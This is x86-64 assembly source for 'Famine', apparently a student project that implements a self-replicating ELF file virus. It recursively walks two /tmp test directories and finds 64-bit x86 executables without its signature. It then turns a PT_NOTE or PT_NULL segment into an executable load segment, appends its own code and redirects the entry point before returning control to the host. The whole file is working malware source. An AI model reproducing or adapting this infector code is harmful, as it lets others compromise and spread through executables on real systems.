bits 64

%include "famine.inc"

global _start

struc dirent64
	.d_ino:      resq 1 ; +0
	.d_off:      resq 1 ; +8
	.d_reclen:   resw 1 ; +16
	.d_type:     resb 1 ; +18
	.d_name:            ; +19
endstruc


section .text

_start:
	sub rsp, 0x8
	push rdx
	push rdi
	push rsi
	push rcx
	push rbx
	mov  rbp, rsp
	sub  rsp, STRUCT_SIZE

	lea rbx, [rel rootdir1]
	.pre_process_dir:
		mov rdi, rbx
		call ft_strlen

		cmp rax, 0
		jle .exit

		cmp rax, 0x1000
		jge .exit

		mov [rbp - CWDPATHSIZE_OFF], rax
	
		mov rdi, rbx
		lea rsi, [rbp - CWDPATH_OFF]
		mov rdx, [rbp - CWDPATHSIZE_OFF]
		call ft_memcpy

		sub rsp, RESV_stack
		call process_root
		add rsp, RESV_stack

		lea rax, [rel rootdir2]
		cmp rbx, rax
		je .exit
		mov rbx, rax
		jmp .pre_process_dir

	.exit:
    	cmp qword [rel original_entry], 0
		je .exit_bare
		jmp .exit_within

	.exit_within:
		lea rax, [rel _start]
		sub rax, [rel virus_vaddr]
		add rax, [rel original_entry]
		add  rsp, STRUCT_SIZE
		mov qword [rsp + 40], rax 

		pop rbx
		pop rcx
		pop rsi
		pop rdi
		pop rdx
		ret

	.exit_bare:
		mov rax, SYS_exit 
		mov rdi, 0
		syscall

process_file:
    push rbx
    push r12
    push r13
    push r14
    push r15
    sub  rsp, 0x100              ; struct stat

    mov  rax, SYS_open
    lea  rdi, [rbp - FILEPATH_OFF]
    mov  rsi, O_RDWR
    mov  rdx, 0
    syscall

    test rax, rax
    js   .eof                    ; open failed
    mov  r12, rax                ; copy fd

    mov  rax, SYS_fstat
    mov  rdi, r12
    mov  rsi, rsp
    syscall

    test rax, rax
    js   .close_fd

    mov  r13, [rsp + 48]         ; st_size (offset 48)
    cmp  r13, 64                 ; must at least fit one ELF64 header
    jl   .close_fd

    mov  rax, SYS_mmap
    xor  rdi, rdi                ; addr = NULL
    mov  rsi, r13                ; file size
    mov  rdx, PROT_RW            ; PROT_READ|PROT_WRITE
    mov  r10, MAP_SHARED
    mov  r8,  r12                ; fd
    xor  r9,  r9                 ; offset = 0
    syscall
    cmp  rax, -4096              ; mmap returns -errno as huge unsigned
    ja   .close_fd
    mov  rbx, rax                ; rbx = mmap base

    mov  eax, 0x464c457f         ; "\x7FELF" magic bytes
    cmp  dword [rbx], eax
    jne  .munmap_close

    cmp  byte [rbx + 4], 2       ; check if 64bit
    jne  .munmap_close

    cmp  byte [rbx + 5], 1       ; check if little indian
    jne  .munmap_close

    cmp  byte [rbx + 6], 1       ; EI_VERSION = EV_CURRENT
    jne  .munmap_close

    movzx eax, word [rbx + 18]
    cmp  eax, 62				 	; check if x86 arch
    jne  .munmap_close

    movzx eax, word [rbx + 16]
    cmp  eax, 2						; ET_EXEC
    je   .check_phdrs
    cmp  eax, 3						; ET_DYN
    jne  .munmap_close

	.check_phdrs:
		cmp  qword [rbx + 32], 0     ; e_phoff
		je   .munmap_close
		cmp  word  [rbx + 56], 0     ; e_phnum
		je   .munmap_close
		jmp  .check_infected

	.check_infected:
		cmp  r13, sig_len            ; must be ≥ sig_len
		jl   .inject_file

		lea  rdi, [rbx + r13]        ; end of file
		sub  rdi, sig_len            ; end of file - sig_len
		sub  rdi, 16				 ; virus vaddr & original entry slots
		lea  rsi, [rel signature]    ; signature string
		mov  rcx, sig_len            ; sig_len
		.cmp_sig_loop:
			mov  al, [rdi]
			cmp  al, [rsi]
			jne  .inject_file
			inc  rdi
			inc  rsi
			dec  rcx
			jnz  .cmp_sig_loop
			jmp  .munmap_close        ; already infected skip

	.inject_file:
		mov  rcx, [rbx + ELF_E_ENTRY]			; ehdr_entry_point
		mov  [rsp + STASH_EENTRY], rcx	; copy it to the stack

		mov  qword [rsp + 0x38], 0      ; saved phdr = 0
		mov  qword [rsp + 0x40], 0		; highest pt_load vaddr = 0

		.scan_phs:
			mov  r14, [rbx + ELF_E_PHOFF]
			add  r14, rbx               ; &phdr[0]
			movzx r15d, word [rbx + ELF_E_PHNUM]	; num of phdrs

			.scan_loop:
				test r15, r15
				jz   .scan_done

				mov  edx, [r14 + PHDR_P_TYPE]	; p_type
				cmp  edx, PT_NULL                     ; check for PT_NULL
				je   .save_ph
				cmp  edx, PT_NOTE                     ; check for PT_NOTE
				je   .save_ph
				cmp  edx, PT_LOAD                     ; check for PT_LOAD
				jne  .next_ph
				mov  rax, [r14 + PHDR_P_VADDR]            ; p_vaddr
				add  rax, [r14 + PHDR_P_MEMSZ]            ; p_memsz
				cmp  rax, [rsp + 0x40]
				jbe  .next_ph
				mov  [rsp + 0x40], rax

				jmp  .next_ph

				.save_ph:
					cmp  qword [rsp + 0x38], 0
					jne  .next_ph
					mov  [rsp + 0x38], r14

				.next_ph:
					add  r14, PHDR_SIZE
					dec  r15
					jmp  .scan_loop

				.scan_done:
					cmp  qword [rsp + 0x38], 0
					je   .munmap_close              ; no PT_NULL/NOTE

					mov  r15, [rsp + 0x40]          ; r15 = highest pt_load addr
					test r15, r15                   ; no PT_LOAD found

					jz   .munmap_close
					add  r15, PAGE_SIZE - 1
					and  r15, ~PAGE_MASK            ; r15 = new_vaddr (page-aligned)

		.convert_phdr:
			mov  r14, r13					; file size
			add  r14, PAGE_SIZE - 1
			and  r14, ~PAGE_MASK			; mem page allignement

			lea  r8, [rel _end]
			lea  rax, [rel _start]
			sub  r8, rax					; r8 = virus size

			mov  rdi, [rsp + 0x38]						; phdr to convert
			mov  dword [rdi + PHDR_P_TYPE],   PT_LOAD
			mov  dword [rdi + PHDR_P_FLAGS],  PF_RX
			mov  [rdi + PHDR_P_OFFSET], r14				; new phdr offset
			mov  [rdi + PHDR_P_VADDR],  r15				; new vaddr
			mov  [rdi + PHDR_P_PADDR],  r15				; new paddr
			mov  [rdi + PHDR_P_FILESZ], r8				; virus size
			mov  [rdi + PHDR_P_MEMSZ],  r8				; virus size (no .bss)
			mov  qword [rdi + PHDR_P_ALIGN], PAGE_SIZE	; P_ALIGN

			mov  [rbx + ELF_E_ENTRY], r15				; overwrite the original entry point

		.inject_virus:
			mov  rax, SYS_pwrite64
			mov  rdi, r12						; file's fd
			lea  rsi, [rel _start]              ; start of the virus
			mov  rdx, r8                        ; size of the virus
			mov  r10, r14                       ; new phdr offset
			syscall

			mov  [rsp + 0x48], r15              ; need pointer, so stash value first
			mov  rax, r14						; new phdr offset
			add  rax, r8                        ; new_offset + virus size
			sub  rax, 16                        ; - 16 (virus vaddr slot)

			mov  rdi, r12
			lea  rsi, [rsp + 0x48]              ; source = stashed new_vaddr
			mov  rdx, 8
			mov  r10, rax
			mov  rax, SYS_pwrite64
			syscall

			mov  rax, r14						; new phdr offset
			add  rax, r8                        ; new_offset + virus size
			sub  rax, 8                        ; - 8 (original_entry slot)

			mov  rdi, r12
			lea  rsi, [rsp + STASH_EENTRY]      ; source = stashed host e_entry
			mov  rdx, 8
			mov  r10, rax
			mov  rax, SYS_pwrite64
			syscall

			mov  rax, r14
			add  rax, r8                        ; new_offset + PARASITE_SIZE


	.munmap_close:
		mov  rax, SYS_munmap
		mov  rdi, rbx
		mov  rsi, r13                ;file size
		syscall

	.close_fd:
		mov  rax, SYS_close
		mov  rdi, r12
		syscall

	.eof:
		add  rsp, 0x100
		pop  r15
		pop  r14
		pop  r13
		pop  r12
		pop  rbx
		ret


process_root:
	;; r12: cwd fd
	mov rax, SYS_write
	mov rdi, 1
	lea rsi, [rbp - CWDPATH_OFF]
	mov rdx, [rbp - CWDPATHSIZE_OFF]
	syscall
	call .print_n

	mov rax, SYS_open
	lea rdi, [rbp - CWDPATH_OFF]
	mov rsi, O_DIRECTORY 
	mov rdx, 0
	syscall
	cmp rax, 0
	jl .custom_ret

	mov r12, rax
	push qword r12

	.ents_read:
		;; r13: ents length
		pop qword r12
		mov rax, SYS_getdents64
		mov rdi, r12
		mov rsi, rsp
		add rsi, 0x8 ; ret

		mov rdx, RESV_stack
		syscall
		cmp rax, 0
		jle .custom_ret
		
		mov r13, rax
		mov rcx, 0
		push qword r12
		.process_ents:
			;; r14: current ents
			;; rcx: counter
			mov r14, rsp
			add r14, 0x10 ; r12+ret
			;;
			add r14, rcx
			push qword r13
			push qword rcx

			;; eliminate "."
			lea rsi, [r14+dirent64.d_name]
			lea rdi, [rel cdir]
			mov rdx, 1
			call ft_strcmp
			cmp rax, 0
			je .process_ents_end

			;; eliminate ".."
			lea rsi, [r14+dirent64.d_name]
			lea rdi, [rel pdir]
			mov rdx, 2
			call ft_strcmp
			cmp rax, 0
			je .process_ents_end
			
			cmp byte [r14+dirent64.d_type], DT_REG
			je .pre_process_file

			cmp byte [r14+dirent64.d_type], DT_DIR
			je .branch_it

			.process_ents_end:
				pop qword rcx
				pop qword r13
				movzx rax, word [r14+dirent64.d_reclen]
				add rcx, rax
				cmp rcx, r13
				jl .process_ents
	
		jmp .ents_read
			

	.custom_ret:
		pop qword rdx
		jmp rdx
	
	.branch_it:
		;;;
		lea rsi, [rbp - CWDPATH_OFF]
		add rsi, [rbp - CWDPATHSIZE_OFF]
		lea rdi, [r14+dirent64.d_name]
		call ft_strlen
		mov rdx, rax
		add [rbp - CWDPATHSIZE_OFF], rdx
		call ft_memcpy
		lea rax, [rbp - CWDPATH_OFF]
		add rax, [rbp - CWDPATHSIZE_OFF]
		mov [rax], byte 0x2f; /
		add [rbp - CWDPATHSIZE_OFF], byte 0x1

		push qword r14

		sub rsp, RESV_stack
		call process_root
		add rsp, RESV_stack

		pop qword r14

		lea rdi, [r14+dirent64.d_name]
		call ft_strlen
		add rax, 0x1
		lea rsi, [rbp - CWDPATH_OFF]
		add rsi, [rbp - CWDPATHSIZE_OFF]
		sub rsi, rax
		mov rdx, rax
		sub [rbp - CWDPATHSIZE_OFF], rax
		call ft_memset

		jmp .process_ents_end

	.pre_process_file:
		lea rsi, [rbp - FILEPATH_OFF]
		lea rdi, [rbp - CWDPATH_OFF]
		mov rdx, [rbp - CWDPATHSIZE_OFF]
		mov [rbp - FILEPATHSIZE_OFF], rdx
		call ft_memcpy
		lea rdi, [r14+dirent64.d_name]
		call ft_strlen
		add [rbp - FILEPATHSIZE_OFF], rax
		lea rsi, [rbp - FILEPATH_OFF]
		add rsi, [rbp - CWDPATHSIZE_OFF]
		lea rdi, [r14+dirent64.d_name]
		mov rdx, rax
		call ft_memcpy

		mov rax, SYS_write
		mov rdi, 1
		lea rsi, [rbp - FILEPATH_OFF]
		mov rdx, [rbp - FILEPATHSIZE_OFF]
		syscall
		call .print_n
		
		call process_file

		lea rsi, [rbp - FILEPATH_OFF]
		mov rdx, [rbp - FILEPATHSIZE_OFF]
		mov qword [rbp - FILEPATHSIZE_OFF], qword 0x0
		call ft_memset
		jmp .process_ents_end

	.print_n:
		mov rax, SYS_write
		mov rdi, 1
		lea rsi, [rel nl]
		mov rdx, 1
		syscall
		ret

ft_memcpy:
	test rdx, rdx
	jz .done
	xor ecx, ecx
	.loop:
		mov al, byte [rdi + rcx]
		mov byte [rsi + rcx], al
		inc rcx
		cmp rcx, rdx
		jne .loop
	.done:
		ret

ft_memset:
	test rdx, rdx
	jz .done
	xor ecx, ecx
	.loop:
		mov byte [rsi + rcx], 0
		inc rcx
		cmp rcx, rdx
		jne .loop
	.done:
		ret

ft_strcmp:
	xor ecx, ecx
	.loop:
		mov r8b, byte [rsi + rcx]
		mov r9b, byte [rdi + rcx]
		test r8b, r8b
		jz .err
		test r9b, r9b
		jz .err
		cmp r8b, r9b
		jne .err
		inc rcx
		cmp rcx, rdx
		jne .loop
		xor eax, eax
		ret
	.err:
		mov eax, 1
		ret

ft_strlen:
	xor eax, eax
	.loop:
		cmp byte [rdi + rax], 0
		je .done
		inc rax
		jmp .loop
	.done:
		ret

cdir:				db ".", 0x0
pdir:				db "..", 0x0
nl:					db 0xa
rootdir1:			db "/tmp/test1/", 0x0
rootdir2:			db "/tmp/test2/", 0x0
signature:			db "Famine version 1.0 (c)oded by Yuuta - beddinao"
sig_len:   			equ $ - signature
virus_vaddr:		dq 0		; always keep at the end of this file
original_entry:		dq 0		; always keep at the end of this file
_end: